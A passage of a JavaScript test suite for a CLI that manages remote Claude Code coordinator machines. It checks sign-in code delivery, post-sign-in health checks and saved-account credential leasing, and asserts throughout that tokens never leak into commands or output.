// P1-5: the code is sent only while `claude auth login` is actually running on the machine.
test('login --code refuses at a code prompt when claude auth login is not running', async () => {
  const f = fixture({ pane: 'Paste the code from your browser:\n> ', loginActive: false });
  coordMachine(f);
  await assert.rejects(main(['login', 'a', '--code', 'OK-code-1'], f.deps), /not waiting for a sign-in code/);
  assert.ok(!f.log.writes.some((w) => w.d === 'OK-code-1'), 'the code was never written to the machine');
});

// P1-5: a code prompt scrolled out of the pane's last lines is transcript text, not a live prompt.
test('login --code refuses a code prompt that is not in the pane\'s last lines', async () => {
  const f = fixture({ pane: 'Paste the code from your browser:\n' + Array.from({ length: 7 }, (_, i) => `  ⎿  worker output ${i}`).join('\n') + '\n' });
  coordMachine(f);
  await assert.rejects(main(['login', 'a', '--code', 'OK-code-1'], f.deps), /not waiting for a sign-in code/);
  assert.ok(!f.log.writes.some((w) => w.d === 'OK-code-1'), 'the code was never written to the machine');
});

// P1-4: a code is never typed into a machine this installation cannot verify.
test('login --code never types into a coordinator without an install label', async () => {
  const f = fixture({ pane: 'Paste the code from your browser:\n> ', machines: [{ sandboxId: 'm1', name: 'coord-a', state: 'running', metadata: { purpose: 'cloudy-cloud', role: 'coordinator', name: 'a' } }] });
  await assert.rejects(main(['login', 'a', '--code', 'OK-code-1'], f.deps), /cannot verify it is yours/);
  assert.ok(!f.log.writes.some((w) => w.d === 'OK-code-1'), 'the code was never written to the machine');
  assert.ok(!f.log.cmds.some((c) => /send-keys|load-buffer/.test(c)));
});

// P2-2: the code travels by mode-600 file and tmux load/paste-buffer — never in a remote command string.
test('login --code sends the code by file into the pane\'s sign-in prompt and waits for the sign-in to land', async () => {
  const f = fixture({ pane: 'Paste the code from your browser:\n> ', auth: [NOT_YET, SIGNED_IN] });
  coordMachine(f);
  await main(['login', 'a', '--code', 'OK-code_#9'], f.deps);
  const file = '/data/home/.config/cloudy-cloud/.signin-code';
  assert.ok(f.log.writes.some((w) => w.p === file && w.d === 'OK-code_#9'), 'the code reaches the machine as a file');
  assert.ok(!f.log.cmds.some((c) => c.includes('OK-code_#9')), 'the code is never in a remote command string');
  const send = f.log.cmds.find((c) => /load-buffer/.test(c));
  assert.equal(send, `chmod 600 '${file}' && tmux load-buffer '${file}' && tmux paste-buffer -t claude && tmux send-keys -t claude Enter; tmux delete-buffer 2>/dev/null; rm -f '${file}'`);
  assert.match(f.log.out.join('\n'), /Coordinator a is signed in to Claude\./);
});

test('login --code - reads the code from stdin (first line) and sends it by file', async () => {
  const f = fixture({ pane: 'Paste the code from your browser:\n> ', auth: [NOT_YET, SIGNED_IN] });
  coordMachine(f);
  await main(['login', 'a', '--code', '-'], { ...f.deps, stdin: async () => '  OK-code_9\nrest of stdin is ignored\n' });
  assert.ok(f.log.writes.some((w) => w.d === 'OK-code_9'), 'the first stdin line, trimmed, is the code');
  assert.ok(!f.log.writes.some((w) => /rest of stdin/.test(w.d)), 'only the first line is used');
  assert.ok(!f.log.cmds.some((c) => c.includes('OK-code_9')), 'the code is never in a remote command string');
  assert.match(f.log.out.join('\n'), /Coordinator a is signed in to Claude\./);
});

// P2-1: the post-sign-in health check runs after a code sign-in too — a dead session is reported, never deleted.
test('login --code keeps the machine and names the stop command when the session hits a limit right after sign-in', async () => {
  const f = fixture({ pane: 'Paste the code from your browser:\n> ', auth: [NOT_YET, SIGNED_IN] });
  coordMachine(f);
  const connect = f.deps.sdk.Sandbox.connect;
  f.deps.sdk.Sandbox.connect = async (id) => {
    const sbx = await connect(id); const run = sbx.commands.run; let n = 0;
    sbx.commands.run = async (cmd, ...r) => (/capture-pane/.test(cmd) && n++ >= 1 ? { stdout: "You've hit your usage limit", stderr: '', exitCode: 0 } : run(cmd, ...r));
    return sbx;
  };
  const e = await main(['login', 'a', '--code', 'OK-code-1'], f.deps).then(() => { throw new Error('no fail'); }, (x) => x);
  assert.match(e.message, /not working after sign-in/);
  assert.match(e.message, /cloudycloud coordinator stop a/);
  assert.deepEqual(f.log.killed, [], 'the post-sign-in check never deletes a machine');
});

// P2-1: a session that exited under sign-in is also reported, not deleted — a reattach must not lose work.
test('login --code keeps the machine when the session exited under sign-in', async () => {
  const f = fixture({ pane: 'Paste the code from your browser:\n> ', auth: [NOT_YET, SIGNED_IN] });
  coordMachine(f);
  const connect = f.deps.sdk.Sandbox.connect;
  f.deps.sdk.Sandbox.connect = async (id) => {
    const sbx = await connect(id); const run = sbx.commands.run; let n = 0;
    sbx.commands.run = async (cmd, ...r) => (/capture-pane/.test(cmd) && n++ >= 1 ? Promise.reject(Object.assign(new Error('no server running on /tmp/tmux-0/default'), { exitCode: 1, stderr: 'no server running' })) : run(cmd, ...r));
    return sbx;
  };
  const e = await main(['login', 'a', '--code', 'OK-code-1'], f.deps).then(() => { throw new Error('no fail'); }, (x) => x);
  assert.match(e.message, /exited/);
  assert.match(e.message, /cloudycloud coordinator stop a/);
  assert.deepEqual(f.log.killed, [], 'the post-sign-in check never deletes a machine');
});

// A Claude error the brief merely quotes (the task is typed into the session) is not a live failure.
test('login --code does not report an error line that is part of the uploaded task brief', async () => {
  const f = fixture({ pane: 'Paste the code from your browser:\n> ', auth: [NOT_YET, SIGNED_IN], task: 'Fix the Invalid API key · Fix external API key problem in our app' });
  coordMachine(f);
  const connect = f.deps.sdk.Sandbox.connect;
  f.deps.sdk.Sandbox.connect = async (id) => {
    const sbx = await connect(id); const run = sbx.commands.run; let n = 0;
    sbx.commands.run = async (cmd, ...r) => (/capture-pane/.test(cmd) && n++ >= 1 ? { stdout: '  ⎿  Invalid API key · Fix external API key', stderr: '', exitCode: 0 } : run(cmd, ...r));
    return sbx;
  };
  await main(['login', 'a', '--code', 'OK-code-1'], f.deps);
  assert.match(f.log.out.join('\n'), /Coordinator a is signed in to Claude\./);
});

test('login --code reports when the sign-in does not land within 60 seconds', async () => {
  const f = fixture({ pane: 'Paste the code from your browser:\n> ', auth: [NOT_YET] });
  coordMachine(f);
  let t = 0;
  await assert.rejects(main(['login', 'a', '--code', 'OK-code-1'], { ...f.deps, now: () => (t += 30_000) }), /still not signed in/);
  assert.ok(f.log.writes.some((w) => w.d === 'OK-code-1'), 'the code was sent');
});

test('login NAME without --code needs a terminal; off one it points at --code', async () => {
  const f = fixture();
  coordMachine(f);
  await assert.rejects(main(['login', 'a'], f.deps), /coordinator login a --code CODE/);
});

test('login NAME on a terminal attaches; a "Login expired" screen prints the /login hint first', async () => {
  const f = fixture({ pane: '  ⎿  Login expired · Please run /login' });
  coordMachine(f);
  const spawned = [];
  const code = await main(['login', 'a'], { ...f.deps, tty: true, spawn: (bin, a, o) => { spawned.push([bin, ...a]); return { status: 0 }; } });
  assert.match(f.log.out.join('\n'), /Type \/login and sign in\./);
  assert.ok(spawned.length, 'the session was attached');
  assert.equal(code, 0);

  // A pane at the sign-in URL (the generic sign-in state) attaches without the hint.
  const g = fixture({ pane: 'Open https://claude.ai/login?state=abc to sign in\n' });
  coordMachine(g);
  const spawned2 = [];
  await main(['login', 'a'], { ...g.deps, tty: true, spawn: (bin, a, o) => { spawned2.push([bin, ...a]); return { status: 0 }; } });
  assert.doesNotMatch(g.log.out.join('\n'), /Type \/login/);
  assert.ok(spawned2.length, 'the session was attached');
});

test('status reports a coordinator waiting for Claude sign-in, next is coordinator login', async () => {
  const signinPane = '  ⎿  Not logged in · Please run /login';
  const f = fixture({ pane: signinPane });
  coordMachine(f);
  await main(['status', 'a'], f.deps);
  assert.match(f.log.out.join('\n'), /waiting for Claude sign-in/);
  assert.match(f.log.out.join('\n'), /Next: cloudycloud coordinator login a/);

  const g = fixture({ pane: signinPane });
  coordMachine(g);
  await main(['status', 'a', '--json'], g.deps);
  const j = JSON.parse(g.log.out[0]);
  assert.equal(j.needsLogin, true);
  assert.equal(j.next, 'cloudycloud coordinator login a');
  assert.equal(j.remoteControlUrl, undefined, 'no Remote Control link while the pane waits at sign-in');
});

test('ls shows "waiting for Claude sign-in" and points Next at coordinator login', async () => {
  const signinPane = '  ⎿  Not logged in · Please run /login';
  const f = fixture({ pane: signinPane });
  coordMachine(f);
  f.deps.ui = tty();
  await main(['ls'], f.deps);
  const text = plainText(f.log.out.join('\n'));
  assert.match(text, /waiting for Claude sign-in/);
  assert.match(text, /Next: cloudycloud coordinator login a/);

  const g = fixture({ pane: signinPane });
  coordMachine(g);
  await main(['ls'], g.deps);
  assert.match(g.log.out.join('\n'), /^a\trunning\t[^\t]+\t[^\t]+\t[^\t]+\twaiting for Claude sign-in$/m);
});

test('cloud on a TTY signs in through the attached pane, then says how it went on detach', async () => {
  const f = fixture({ auth: [NOT_YET] });
  const spawned = [];
  await main(['cloud', '--name', 'boss'], { ...f.deps, cwd: ghRepo(), tty: true, ask: async () => 'y', spawn: localSpawn(spawned) });
  const text = f.log.out.join('\n');
  assert.match(text, /Sign in to Claude in the window that opens \(each coordinator has its own sign-in\)\./);
  assert.ok(spawned.some((a) => a.some((x) => /tmux.*attach.*claude/.test(x))), 'attached to the sign-in pane');
  assert.match(text, /Not signed in yet — run: cloudycloud coordinator login boss/);
});

test('login --code never types into a same-named coordinator of a different installation', async () => {
  const foreign = { sandboxId: 'm1', name: 'coord-boss', state: 'running', metadata: { purpose: 'cloudy-cloud', role: 'coordinator', name: 'boss', install: 'otherinstall1234' } };
  const f = fixture({ machines: [foreign], pane: 'Paste the code from your browser:\n> ' });
  await assert.rejects(main(['login', 'boss', '--code', 'OK-code-1'], f.deps), /belongs to a different cloudycloud installation/);
  assert.ok(!f.log.cmds.some((c) => /send-keys|load-buffer/.test(c)));
  assert.ok(!f.log.writes.some((w) => w.d === 'OK-code-1'), 'the code was never written to the machine');
});

// ---- P1-1: only a claude.ai sign-in counts, checked without the credential env vars ----
test('loggedIn true with a non-claude.ai authMethod still needs sign-in, checked under env -u', async () => {
  for (const auth of [JSON.stringify({ loggedIn: true }), JSON.stringify({ loggedIn: true, authMethod: 'apiKey' })]) {
    const f = fixture({ auth: [auth] });
    const res = await main([...START, '--json'], f.deps);
    assert.equal(res.needsLogin, true, `${auth} is not a claude.ai sign-in`);
    const check = f.log.cmds.find((c) => /auth status/.test(c));
    assert.match(check, /^env -u CLAUDE_CODE_OAUTH_TOKEN -u ANTHROPIC_API_KEY claude auth status --json$/, 'the check runs without the credential env vars');
  }
});

// ---- P1-3: a saved image without CLOUDY_CLOUD_SNAPSHOT_CLEAN gets one warning line on start ----
test('start warns once when the saved image predates the credential check, and never when it is marked clean', async () => {
  const f = fixture();
  delete f.deps.env.CLOUDY_CLOUD_SNAPSHOT_CLEAN;
  const notes = [];
  await main(START, { ...f.deps, note: (s) => notes.push(s) });
  assert.ok(notes.some((n) => /holds a Claude sign-in and is no longer needed/.test(n)), JSON.stringify(notes));
  // The marker finishSave writes keeps an image saved by this version quiet.
  const g = fixture();
  g.deps.env.CLOUDY_CLOUD_SNAPSHOT_CLEAN = 'sn_1'; // the value loadEnv reads back from the saved config
  const gNotes = [];
  await main(START, { ...g.deps, note: (s) => gNotes.push(s) });
  assert.ok(!gNotes.some((n) => /no longer needed/.test(n)), JSON.stringify(gNotes));
});

test('finishSave marks the saved snapshot clean', async () => {
  const f = fixture();
  await main(['image'], f.deps);
  assert.match(readFileSync(f.configFile, 'utf8'), /^CLOUDY_CLOUD_SNAPSHOT_CLEAN=sn_new$/m);
});

// ---- P1-4/P2-4: a sign-in URL is reported only for our own coordinator, only while login runs, never truncated ----
test('status gives a sign-in URL only for our own coordinator while claude auth login runs', async () => {
  const pane = 'Open https://claude.ai/login?state=abc123 to sign in\n';
  const f = fixture({ pane });
  coordMachine(f);
  await main(['status', 'a', '--json'], f.deps);
  assert.equal(JSON.parse(f.log.out[0]).loginUrl, 'https://claude.ai/login?state=abc123');
  // No install label: the machine cannot be verified as ours, so no URL is reported from its pane.
  const g = fixture({ pane, machines: [{ sandboxId: 'm1', name: 'coord-a', state: 'running', metadata: { purpose: 'cloudy-cloud', role: 'coordinator', name: 'a' } }] });
  await main(['status', 'a', '--json'], g.deps);
  const gj = JSON.parse(g.log.out[0]);
  assert.equal(gj.needsLogin, true);
  assert.equal(gj.loginUrl, undefined, 'an unverified coordinator gets no sign-in URL');
  // Ours, but `claude auth login` is not running: a URL left on the pane is not a live sign-in link.
  const h = fixture({ pane, loginActive: false });
  coordMachine(h);
  await main(['status', 'a', '--json'], h.deps);
  assert.equal(JSON.parse(h.log.out[0]).loginUrl, undefined);
});

test('a sign-in URL over 4096 characters is reported as no URL at all', async () => {
  const f = fixture({ pane: `Open https://claude.ai/login?state=${'x'.repeat(4200)} to sign in\n` });
  coordMachine(f);
  await main(['status', 'a', '--json'], f.deps);
  assert.equal(JSON.parse(f.log.out[0]).loginUrl, undefined, 'a too-long URL is dropped whole, never truncated');
});

// ---- P2-1/P2-7: the post-sign-in health check runs after an interactive attach returns too ----
test('login on a terminal keeps the machine and names the stop command when the session shows a limit on return from attach', async () => {
  const f = fixture({ pane: "You've hit your monthly spend limit" });
  coordMachine(f);
  const e = await main(['login', 'a'], { ...f.deps, tty: true, spawn: () => ({ status: 0 }) }).then(() => { throw new Error('no fail'); }, (x) => x);
  assert.match(e.message, /not working after sign-in/);
  assert.match(e.message, /cloudycloud coordinator stop a/);
  assert.deepEqual(f.log.killed, [], 'the post-sign-in check never deletes a machine');
});

// A plain reattach (`cloud` finding its own coordinator) must never delete it — whatever the screen shows,
// the report names the stop command and the machine stays.
test('a reattached cloud session that exited is reported with the stop command; the machine is kept', async () => {
  const f = fixture();
  f.machines.push(own(f));
  const connect = f.deps.sdk.Sandbox.connect;
  f.deps.sdk.Sandbox.connect = async (id) => {
    const sbx = await connect(id); const run = sbx.commands.run;
    sbx.commands.run = async (cmd, ...r) => (/capture-pane/.test(cmd) ? Promise.reject(Object.assign(new Error('no server running on /tmp/tmux-0/default'), { exitCode: 1, stderr: 'no server running' })) : run(cmd, ...r));
    return sbx;
  };
  const spawned = [];
  const e = await main(['cloud', '--name', 'boss'], { ...f.deps, cwd: ghRepo(), tty: true, spawn: localSpawn(spawned) }).then(() => { throw new Error('no fail'); }, (x) => x);
  assert.match(e.message, /exited/);
  assert.match(e.message, /cloudycloud coordinator stop boss/);
  assert.deepEqual(f.log.killed, [], 'a reattach never deletes the machine');
});

test('the terminal start labels a pending sign-in link "Sign-in link", never "Remote Control"', async () => {
  const src = (await import('node:fs')).readFileSync(new URL('../src/coordinator.mjs', import.meta.url), 'utf8');
  assert.match(src, /linkLines\(u, loginUrl, 'Sign-in link'\)/);
  assert.match(src, /linkLines\(u, r\.loginUrl, 'Sign-in link'\)/);
});

// ---- Saved Claude accounts: sign in once per account; one account serves one coordinator at a time ----
// Every assertion about the token: it may travel ONLY as the payload of files.write (the secret route) —
// never in a command string, output line, note, error or the index.
const accDir = (f) => accounts.accountsDir(f.deps.env);
const CRED = (expiresAt, refresh = TOK) => JSON.stringify({ claudeAiOauth: { accessToken: 'sk-ant-access-x', refreshToken: refresh, expiresAt, scopes: [] } });
const seedAccount = (f, label, { cred = CRED(9e12), ...entry } = {}) => {
  const dir = accDir(f);
  if (cred) accounts.saveCredential(dir, label, cred);
  if (Object.keys(entry).length) accounts.updateAccount(dir, label, (e) => ({ ...e, ...entry }));
};
const assertNoToken = (f, ...extra) => {
  const all = [...f.log.out, ...f.log.notes, ...f.log.cmds, ...extra].join('\n');
  assert.ok(!all.includes(TOK), `a token leaked to an output or command: ${all.slice(0, 300)}`);
};
const ownMachine = (f, name, extra = {}) => f.machines.push({ sandboxId: 'm1', name: `coord-${name}`, state: 'running', startedAt: new Date('2026-01-02T03:04:05Z'), metadata: { purpose: 'cloudy-cloud', role: 'coordinator', name, install: f.iid, ...extra } });

test('login --code saves the finished sign-in as an account under the email label, mode 600 in a mode-700 dir', async () => {
  const f = fixture({ pane: 'Enter the code from your browser', cred: CRED(9e12), auth: [JSON.stringify({ loggedIn: true, authMethod: 'claude.ai', storedClaudeAiLogin: true, email: 'me@example.com' })] });
  ownMachine(f, 'boss');
  await main(['login', 'boss', '--code', 'ABC123'], f.deps);
  const dir = accDir(f);
  assert.equal(readFileSync(accounts.credFile(dir, 'me@example.com'), 'utf8'), CRED(9e12));
  const idx = accounts.readIndex(dir);
  assert.equal(idx['me@example.com'].email, 'me@example.com');
  assert.ok(idx['me@example.com'].lastUsed > 0);
  assert.match(f.log.out.join('\n'), /Saved this sign-in as account me@example\.com; new coordinators reuse it\./);
  assert.equal(statSync(dir).mode & 0o777, 0o700);
  assert.equal(statSync(accounts.credFile(dir, 'me@example.com')).mode & 0o777, 0o600);
  assert.ok(!readFileSync(join(dir, 'index.json'), 'utf8').includes(TOK), 'the index holds no token');
  assertNoToken(f);
});

test('login --account LABEL saves under that label; without a label or email the fallback is account-N', async () => {
  const f = fixture({ pane: 'Enter the code from your browser', cred: CRED(9e12) });
  ownMachine(f, 'boss');
  await main(['login', 'boss', '--code', 'X', '--account', 'work'], f.deps);
  assert.equal(readFileSync(accounts.credFile(accDir(f), 'work'), 'utf8'), CRED(9e12));
  assert.match(f.log.out.join('\n'), /as account work;/);

  const g = fixture({ pane: 'Enter the code from your browser', cred: CRED(9e12) });
  ownMachine(g, 'boss');
  await main(['login', 'boss', '--code', 'X'], g.deps);
  assert.equal(readFileSync(accounts.credFile(accDir(g), 'account-1'), 'utf8'), CRED(9e12));
  assert.match(g.log.out.join('\n'), /as account account-1;/);
  assertNoToken(g);
});

test('start picks the free account used least recently, delivers its credential before tmux and records the lease', async () => {
  const f = fixture({ cred: CRED(9e12) });
  seedAccount(f, 'old', { email: 'a@x', lastUsed: 500 });
  seedAccount(f, 'new', { email: 'b@x', lastUsed: 100 });
  await main(['start', 'boss', '--repo', 'https://github.com/o/r'], f.deps);
  assert.equal(f.log.create[0].opts.metadata.account, undefined, 'the account label never rides machine metadata (#216)');
  const delivery = f.log.writes.find((w) => /credentials\.new$/.test(w.p));
  assert.equal(delivery?.d, CRED(9e12), 'the credential went by file write, never a command string');
  const marker = f.log.cmds.findIndex((c) => /credentials-removed/.test(c));
  const tmuxAt = f.log.cmds.findIndex((c) => /tmux new-session/.test(c));
  assert.ok(marker > -1 && tmuxAt > marker, 'the .credentials-removed marker was written before the tmux session');
  const idx = accounts.readIndex(accDir(f));
  assert.equal(idx.new.leasedBy.name, 'boss');
  assert.equal(idx.new.leasedBy.machineId, 'm_new');
  assert.equal(idx.new.email, 'b@x');
  assert.ok(idx.new.leasedAt > 0 && idx.new.lastUsed > 0);
  assert.match(f.log.out.join('\n'), /Signed in with saved account new\./);
  assertNoToken(f);
});

test('start --account LABEL picks that account; a leased label is refused naming the holding coordinator', async () => {
  const f = fixture({ cred: CRED(9e12) });
  seedAccount(f, 'work', { email: 'a@x' });
  seedAccount(f, 'free', { email: 'b@x', lastUsed: 1 });
  await main(['start', 'boss', '--repo', 'https://github.com/o/r', '--account', 'work'], f.deps);
  assert.equal(f.log.create[0].opts.metadata.account, undefined, 'the account label never rides machine metadata (#216)');
  assert.equal(accounts.readIndex(accDir(f)).work.leasedBy?.name, 'boss', 'the --account pick was leased to this coordinator');

  const g = fixture();
  seedAccount(g, 'held', { leasedBy: { name: 'other', machineId: 'm2', provider: 'instabox' }, leasedAt: 1 });
  const e = await main(['start', 'boss', '--repo', 'https://github.com/o/r', '--account', 'held'], g.deps).then(() => { throw new Error('no fail'); }, (x) => x);
  assert.match(e.message, /used by coordinator other/);
  assert.equal(g.log.create.length, 0, 'no machine was created');
  const e2 = await main(['start', 'boss', '--repo', 'https://github.com/o/r', '--account', 'nope'], g.deps).then(() => { throw new Error('no fail'); }, (x) => x);
  assert.match(e2.message, /no saved account nope/i);
});

test('start with every saved account leased, limited or stale falls back to the browser sign-in', async () => {
  const f = fixture({ auth: [NOT_YET] });
  seedAccount(f, 'work', { leasedBy: { name: 'other', machineId: 'm2', provider: 'instabox' } });
  seedAccount(f, 'lim', { limitedUntil: Date.now() + 3_600_000 });
  seedAccount(f, 'gone', { needsSignIn: true });
  const r = await main(['start', 'boss', '--repo', 'https://github.com/o/r'], f.deps);
  assert.equal(r.needsLogin, true);
  assert.equal(f.log.create[0].opts.metadata.account, undefined, 'no account rides the machine labels');
  assert.ok(!f.log.writes.some((w) => /\.credentials\.json$/.test(w.p)), 'no credential was delivered');
  assert.match(f.log.out.join('\n'), /waiting for its Claude sign-in/);
});

test('a delivered account that still signs out is marked needsSignIn and the lease releases on failure', async () => {
  const f = fixture({ cred: CRED(9e12), auth: [NOT_YET] });
  seedAccount(f, 'work', { email: 'a@x' });
  const r = await main(['start', 'boss', '--repo', 'https://github.com/o/r', '--account', 'work'], f.deps);
  assert.equal(r.needsLogin, true, 'the coordinator falls back to its browser sign-in');
  const idx = accounts.readIndex(accDir(f));
  assert.equal(idx.work.needsSignIn, true, 'the stale delivered credential was marked');
  assert.equal(idx.work.leasedBy.name, 'boss', 'the lease stays — nothing is released silently');
});

test('stop syncs the machine credential back before deleting, then releases the lease', async () => {
  const newer = CRED(9e12 + 1);
  const f = fixture({ cred: newer });
  ownMachine(f, 'boss', { account: 'work' });
  seedAccount(f, 'work', { email: 'a@x', leasedBy: { name: 'boss', machineId: 'm1', provider: 'instabox' } });
  await main(['stop', 'boss'], f.deps);
  assert.deepEqual(f.log.killed, ['m1']);
  assert.equal(readFileSync(accounts.credFile(accDir(f), 'work'), 'utf8'), newer, 'the newest credential came back to the laptop');
  const idx = accounts.readIndex(accDir(f));
  assert.equal(idx.work.leasedBy, undefined, 'the lease was released');
  assert.equal(idx.work.email, 'a@x', 'the account itself remains saved');
  assertNoToken(f);
});

test('ls releases a lease whose coordinator a complete listing no longer shows, and syncs a live one', async () => {
  const f = fixture({ cred: CRED(9e12 + 1) });
  ownMachine(f, 'boss', { account: 'work' });
  seedAccount(f, 'work', { leasedBy: { name: 'boss', machineId: 'm1', provider: 'instabox' } });
  seedAccount(f, 'ghost', { leasedBy: { name: 'gone', machineId: 'm_gone', provider: 'instabox' } });
  await main(['ls'], f.deps);
  const idx = accounts.readIndex(accDir(f));
  assert.equal(idx.ghost.leasedBy, undefined, 'a machine the listing does not show frees its account');
  assert.equal(idx.work.leasedBy.name, 'boss', 'a live coordinator keeps its lease');
  assert.equal(readFileSync(accounts.credFile(accDir(f), 'work'), 'utf8'), CRED(9e12 + 1), 'the live one synced back');
  assertNoToken(f);
});

test('a dead sign-in on a leased account marks it needsSignIn; the lease stays and login is the next step', async () => {
  // The pane shows an expired session and the machine's own auth status confirms signed out —
  // pane text alone never marks an account.
  const f = fixture({ pane: 'OAuth session expired and could not be refreshed\n', cred: CRED(9e12), auth: [NOT_YET] });
  ownMachine(f, 'boss', { account: 'work' });
  seedAccount(f, 'work', { email: 'a@x', leasedBy: { name: 'boss', machineId: 'm1', provider: 'instabox' } });
  await main(['status', 'boss'], f.deps);
  const idx = accounts.readIndex(accDir(f));
  assert.equal(idx.work.needsSignIn, true);
  assert.equal(idx.work.leasedBy.name, 'boss', 'the lease is not released silently');
  assert.match(f.log.out.join('\n'), /waiting for Claude sign-in/);
  assert.match(f.log.out.join('\n'), /coordinator login boss/);
});

test('a usage-limit screen marks the account limitedUntil so the next start picks another', async () => {
  const f = fixture({ pane: "You've hit your usage limit\n" });
  ownMachine(f, 'boss', { account: 'work' });
  seedAccount(f, 'work', { leasedBy: { name: 'boss', machineId: 'm1', provider: 'instabox' } });
  seedAccount(f, 'alt', { email: 'b@x' });
  const t0 = Date.now();
  await main(['status', 'boss'], f.deps);
  const idx = accounts.readIndex(accDir(f));
  assert.ok(idx.work.limitedUntil > t0, 'limitedUntil was set');
  assert.equal(idx.work.leasedBy.name, 'boss', 'a running coordinator keeps its account');
  // The next start picks the other free account instead.
  const g = fixture({ cred: CRED(9e12) });
  seedAccount(g, 'work', { leasedBy: { name: 'boss', machineId: 'm1', provider: 'instabox' }, limitedUntil: Date.now() + 3_600_000 });
  seedAccount(g, 'alt', { email: 'b@x', lastUsed: 5 });
  await main(['start', 'next', '--repo', 'https://github.com/o/r'], g.deps);
  assert.equal(accounts.readIndex(accDir(g)).alt.leasedBy?.name, 'next', 'the next start picked the other free account');
});

test('accounts ls prints label, email, state and last used; --json prints the same rows', async () => {
  const f = fixture();
  const now = Date.now();
  ownMachine(f, 'boss', { account: 'work' }); // the listing shows the lease holder alive
  seedAccount(f, 'work', { email: 'a@x', leasedBy: { name: 'boss', machineId: 'm1', provider: 'instabox' }, lastUsed: now });
  seedAccount(f, 'free', { email: 'b@x', lastUsed: now });
  seedAccount(f, 'lim', { limitedUntil: now + 3_600_000 });
  seedAccount(f, 'stale', { needsSignIn: true });
  await main(['accounts', 'ls'], f.deps);
  const text = f.log.out.join('\n');
  for (const l of ['work', 'free', 'lim', 'stale']) assert.match(text, new RegExp(`\\b${l}\\b`));
  assert.match(text, /used by boss/);
  assert.match(text, /limited until/);
  assert.match(text, /needs sign-in/);
  await main(['accounts', 'ls', '--json'], f.deps);
  const all = JSON.parse(f.log.out.at(-1)), j = all.filter((r) => !r.use);
  assert.equal(j.length, 4);
  assert.deepEqual(all.filter((r) => r.use), [{ label: 'Claude account 1', state: 'ready', use: 'cloud agents' }]);
  assert.equal(j.find((r) => r.label === 'work').state, 'used by boss');
  assert.equal(j.find((r) => r.label === 'free').state, 'free');
  assert.ok(!JSON.stringify(j).includes(TOK), 'no token in the JSON');
});

test('accounts ls on an empty index explains itself and never lists a phantom', async () => {
  const f = fixture();
  await main(['accounts', 'ls'], f.deps);
  assert.match(f.log.out.join('\n'), /No saved accounts yet/);
});

test('accounts rm deletes only the local file and index entry and says the Claude account is unaffected; a leased one refuses', async () => {
  const f = fixture();
  seedAccount(f, 'work', { email: 'a@x' });
  await main(['accounts', 'rm', 'work'], f.deps);
  assert.equal(existsSync(accounts.credFile(accDir(f), 'work')), false);
  assert.equal(accounts.readIndex(accDir(f)).work, undefined);
  assert.match(f.log.out.join('\n'), /The Claude account itself is unaffected/);
  seedAccount(f, 'held', { leasedBy: { name: 'boss', machineId: 'm1', provider: 'instabox' } });
  const e = await main(['accounts', 'rm', 'held'], f.deps).then(() => { throw new Error('no fail'); }, (x) => x);
  assert.match(e.message, /used by coordinator boss/);
  assert.ok(existsSync(accounts.credFile(accDir(f), 'held')), 'a leased account keeps its file');
  const e2 = await main(['accounts', 'rm', 'nope'], f.deps).then(() => { throw new Error('no fail'); }, (x) => x);
  assert.match(e2.message, /no saved account nope/i);
});

test('accounts sync copies each leased machine credential back and releases gone coordinators', async () => {
  const newer = CRED(9e12 + 5);
  const f = fixture({ cred: newer });
  ownMachine(f, 'boss', { account: 'work' });
  seedAccount(f, 'work', { leasedBy: { name: 'boss', machineId: 'm1', provider: 'instabox' } });
  seedAccount(f, 'gone', { leasedBy: { name: 'ghost', machineId: 'm_gone', provider: 'instabox' } });
  await main(['accounts', 'sync'], f.deps);
  assert.equal(readFileSync(accounts.credFile(accDir(f), 'work'), 'utf8'), newer);
  const idx = accounts.readIndex(accDir(f));
  assert.equal(idx.gone.leasedBy, undefined, 'the gone coordinator released its account');
  const text = f.log.out.join('\n');
  assert.match(text, /work: synced a newer credential\./);
  assert.match(text, /gone: coordinator ghost is gone/);
  assertNoToken(f);
});

test('a leased account relaunches the sync watcher on the next command; the watcher exits when nothing is leased', async () => {
  const f = fixture({ cred: CRED(9e12) });
  ownMachine(f, 'boss', { account: 'work' });
  seedAccount(f, 'work', { leasedBy: { name: 'boss', machineId: 'm1', provider: 'instabox' } });
  await main(['ls'], f.deps);
  assert.equal(f.log.watchers, 1, 'a leased account with no live watcher resumes the sync');
  // `accounts sync --watch` itself: one pass over the leased machine, then it loops until nothing is leased —
  // the machine here stays, so it would loop forever; a second watcher must be refused instead.
  const piddir = accDir(f);
  writeFileSync(join(piddir, accounts.WATCH_PID), String(process.pid));
  await main(['accounts', 'sync', '--watch'], f.deps);
  assert.ok(!f.log.out.join('\n').includes('synced'), 'a second watcher exits at once without syncing');
  // With the lock free, a watch run releases leases whose machines are gone, then exits once nothing is leased.
  unlinkSync(join(piddir, accounts.WATCH_PID));
  accounts.release(piddir, 'work');
  seedAccount(f, 'gone', { leasedBy: { name: 'ghost', machineId: 'm_gone', provider: 'instabox' } });
  await main(['accounts', 'sync', '--watch'], f.deps);
  const idx = accounts.readIndex(accDir(f));
  assert.equal(idx.gone.leasedBy, undefined, 'the watch pass released the gone coordinator');
  assert.equal(existsSync(join(piddir, accounts.WATCH_PID)), false, 'the pid file was released on exit');
});

test('a saved credential never reaches a command, an output or the index — only the secret-file write', async () => {
  const f = fixture({ cred: CRED(9e12) });
  seedAccount(f, 'work', { email: 'a@x' });
  await main(['start', 'boss', '--repo', 'https://github.com/o/r', '--account', 'work'], f.deps);
  assertNoToken(f);
  assert.ok(!readFileSync(join(accDir(f), 'index.json'), 'utf8').includes(TOK));
  assert.ok(f.log.writes.some((w) => w.p.endsWith('credentials.new') && w.d === CRED(9e12)), 'the token rode the file route only');
});

test('accounts --help prints its own usage within 80 columns; unknown subcommands are guided', async () => {
  const out = [];
  await main(['accounts', '--help'], { env: {}, out: (s) => out.push(s), get sdk() { throw new Error('must not load SDK'); } });
  assert.match(out.join('\n'), /Usage: cloudycloud accounts/);
  for (const l of out.join('\n').split('\n')) assert.ok(l.length <= 80, `${l.length} columns: ${l}`);
  const f = fixture();
  const e = await main(['accounts', 'bogus'], f.deps).then(() => { throw new Error('no fail'); }, (x) => x);
  assert.match(e.message, /cloudycloud accounts/);
});

test('login --account on a coordinator already leasing another account refuses instead of renaming it', async () => {
  const f = fixture({ pane: 'Enter the code from your browser', cred: CRED(9e12) });
  ownMachine(f, 'boss', { account: 'work' });
  seedAccount(f, 'work', { leasedBy: { name: 'boss', machineId: 'm1', provider: 'instabox' } });
